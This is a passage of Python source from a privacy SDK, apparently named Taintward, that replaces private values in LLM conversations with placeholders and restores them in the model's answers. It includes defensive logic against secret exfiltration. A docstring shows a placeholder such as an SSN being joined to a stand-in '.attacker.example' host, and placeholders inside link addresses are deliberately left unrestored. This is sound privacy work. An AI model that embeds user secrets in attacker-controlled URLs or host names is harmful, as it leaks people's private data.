_PARTIAL_DOUBLE = re.compile(r"(?:\{\{|\[\[)[ \t]*[\w \-\\＿]*[}\]]")
_OPENERS = frozenset("<&[{(\\«‹〈《＜【「『")


def _wordish(c: str) -> bool:
    return c.isalnum() or c in "_＿\\"


def _hold_from(text: str, max_hold: int) -> int:
    """Index from which ``text`` must be held back (``len(text)`` when none)."""
    start = max(0, len(text) - max_hold)
    # A bare form (PERSON_1) can be cut anywhere: hold a trailing word run.
    cut = len(text)
    while cut > start and _wordish(text[cut - 1]):
        cut -= 1
    for i in range(start, cut):
        if text[i] in _OPENERS:
            rest = text[i:]
            if (_PARTIAL_ENTITY.fullmatch(rest) or _PARTIAL.fullmatch(rest)
                    or _PARTIAL_DOUBLE.fullmatch(rest)):
                cut = i
                break
    return _hold_host(text, cut)


def _hold_host(text: str, cut: int) -> int:
    """Do not emit a placeholder before the text after it shows whether it
    is part of a host name ("<SSN_1>" then ".attacker.example"): hold from
    the last placeholder when what follows it, up to ``cut``, may still
    become one (see ``in_url``)."""
    last = None
    for m in _TOLERANT_RE.finditer(text, max(0, len(text) - _HOST_HOLD), cut):
        last = m
    if last is not None and _HOST_AFTER_PARTIAL.fullmatch(text, last.end(), cut):
        return last.start()
    return cut


def _canonical(m: re.Match) -> str:
    return f"<{m.group(1).upper()}_{int(m.group(2))}>"


def _norm_label(raw: str) -> str:
    """'Aws key', 'AWS\\_KEY', full-width 'ＰＥＲＳＯＮ' -> 'AWS_KEY' / 'PERSON'."""
    label = unicodedata.normalize("NFKC", raw).upper()
    return re.sub(r"[\s\-\\_]+", "_", label).strip("_")


# ---------------------------------------------------------------------------
# Run scope
# ---------------------------------------------------------------------------

# The map of the current run. A copied context (LangChain tool threads,
# asyncio tasks) still points at the same map object, so every call in the
# run shares it.
_CURRENT: contextvars.ContextVar[PlaceholderMap | None] = contextvars.ContextVar(
    "taintward_placeholders", default=None
)


def current() -> PlaceholderMap | None:
    """The placeholder map of the current run, or None outside a run."""
    return _CURRENT.get()


def activate(pmap: PlaceholderMap) -> contextvars.Token:
    """Make ``pmap`` the current map. Pair with ``deactivate``."""
    return _CURRENT.set(pmap)


def deactivate(token: contextvars.Token) -> None:
    """End the scope started by ``activate``: clear the map and unset it."""
    pmap = _CURRENT.get()
    try:
        _CURRENT.reset(token)
    except ValueError:  # reset from another context
        _CURRENT.set(None)
    if pmap is not None:
        pmap.clear()


@contextlib.contextmanager
def scope(pmap: PlaceholderMap | None = None) -> Iterator[PlaceholderMap]:
    """``with scope() as pmap:`` one placeholder map for the block."""
    pmap = pmap if pmap is not None else PlaceholderMap()
    tok = activate(pmap)
    try:
        yield pmap
    finally:
        deactivate(tok)


def restore(value: Any, pmap: PlaceholderMap | None = None) -> Any:
    """Restore placeholders with ``pmap`` (default: the current run's map).

    Use it for output the adapters do not restore themselves, for example
    text you collected from a stream."""
    pmap = pmap if pmap is not None else current()
    return pmap.restore(value) if pmap is not None else value


# ---------------------------------------------------------------------------
# Helping the model, and checking its answer
# ---------------------------------------------------------------------------

log = logging.getLogger("taintward.sdk")

# Short on purpose: it is added to every request that has placeholders.
INSTRUCTION = (
    "Some values in this conversation were replaced by placeholders: {names}. "
    "Each one stands for a real value the user already gave, so it is not a blank "
    "to fill in and it is safe to repeat. Copy each placeholder exactly as written, "
    "with the angle brackets, wherever you need that value: in text, lists, JSON, "
    "code and tool call arguments. Keep placeholders unchanged when you translate. "
    "Do not invent new placeholders and do not ask for the real values."
)
_INSTRUCTION_MAX = 20  # placeholders named in the instruction


class PlaceholderRestoreError(RuntimeError):
    """Strict mode: the model's answer has placeholders that could not be
    restored. ``lost`` and ``unknown`` hold the placeholder forms (never
    values)."""

    def __init__(self, lost: list[str], unknown: list[str]):
        self.lost, self.unknown = lost, unknown
        super().__init__(
            "model answer has placeholders that could not be restored: "
            + ", ".join((lost + unknown)[:10]))


def placeholders_in(value: Any) -> list[str]:
    """Canonical placeholders found in a request payload, in order of first
    appearance (exact forms only: this is what Taintward itself wrote)."""
    out: dict[str, None] = {}

    def walk(v: Any, depth: int = 0) -> None:
        if depth > 64:
            return
        if isinstance(v, str):
            for m in PLACEHOLDER_RE.finditer(v):
                out.setdefault(_canonical(m), None)
        elif isinstance(v, Mapping):
            for x in v.values():
                walk(x, depth + 1)
        elif isinstance(v, (list, tuple)):
            for x in v:
                walk(x, depth + 1)
        else:
            content = getattr(v, "content", None)  # LangChain messages
            if content is not None:
                walk(content, depth + 1)
            for name in ("tool_calls", "additional_kwargs"):
                if getattr(v, name, None):
                    walk(getattr(v, name), depth + 1)

    walk(value)
    return list(out)


def instruction_for(names: list[str]) -> str:
    """The system line that asks the model to copy ``names`` exactly."""
    shown = names[:_INSTRUCTION_MAX]
    text = ", ".join(shown) + (", ..." if len(names) > len(shown) else "")
    return INSTRUCTION.format(names=text)


def _strings_and_json(value: Any) -> Iterator[str]:
    """Every string in ``value`` that may hold a placeholder form, and the
    strings inside one that is a JSON document (tool call arguments): restore
    reads those parsed, where "\\nPERSON_1" is a bare PERSON_1."""
    for s in _strings(value):
        if not _TOLERANT_RE.search(s) and not _GLUED_RE.search(s) and "\\" not in s:
            continue
        yield s
        if s.lstrip()[:1] in ("{", "[") and "\\" in s:
            try:
                doc = json.loads(s)
            except ValueError:
                continue
            yield from _strings(doc)


def _strings(value: Any, depth: int = 0) -> Iterator[str]:
    if depth > 64:
        return
    if isinstance(value, str):
        if "\\u003c" in value and value.lstrip()[:1] in ("{", "["):
            try:  # JSON tool arguments with an escaped "<" (Ollama)
                yield from _strings(json.loads(value), depth + 1)
                return
            except ValueError:
                pass
        yield value
    elif isinstance(value, Mapping):
        for v in value.values():
            yield from _strings(v, depth + 1)
    elif isinstance(value, (list, tuple)):
        for v in value:
            yield from _strings(v, depth + 1)


def check_output(pmap: PlaceholderMap, raw_output: Any, *, span: Any = None,
                 strict: bool = False, spaced: bool = True) -> dict[str, list[str]]:
    """Check a model answer (the placeholder version, before restore).

    Records ``taintward.placeholders.repaired`` / ``.lost`` / ``.unknown`` /
    ``.blocked`` on ``span`` (placeholder forms only, never values), logs a
    warning when something could not be restored, and raises
    ``PlaceholderRestoreError`` in strict mode. Blocked placeholders (inside
    a link address, gap G1) are logged but never raise. ``spaced=False`` for
    a streamed answer (see ``PlaceholderMap.diagnose``)."""
    found: dict[str, list[str]] = {"repaired": [], "lost": [], "unknown": [], "blocked": []}
    for s in _strings(raw_output):
        for k, v in pmap.diagnose(s, spaced=spaced).items():
            found[k].extend(v)
    if span is not None:
        for k, v in found.items():
            if v:
                try:
                    span.set_attribute(f"taintward.placeholders.{k}", list(dict.fromkeys(v))[:20])
                except Exception:  # pragma: no cover - a span that is already ended
                    pass
    if found["lost"] or found["unknown"]:
        log.warning("taintward: model answer has placeholders that could not be restored "
                    "(lost: %s; unknown: %s)", found["lost"][:5], found["unknown"][:5])
        if strict:
            raise PlaceholderRestoreError(found["lost"], found["unknown"])
    if found["blocked"]:
        log.warning("taintward: placeholders inside link addresses were not restored: %s",
                    found["blocked"][:5])
    return found


__all__ = [
    "PLACEHOLDER_RE", "PlaceholderMap", "KnownSpan", "label_for",
    "current", "activate", "deactivate", "scope", "restore",
    "INSTRUCTION", "PlaceholderRestoreError", "placeholders_in", "instruction_for",
    "check_output", "in_url", "StreamRestorer",
]
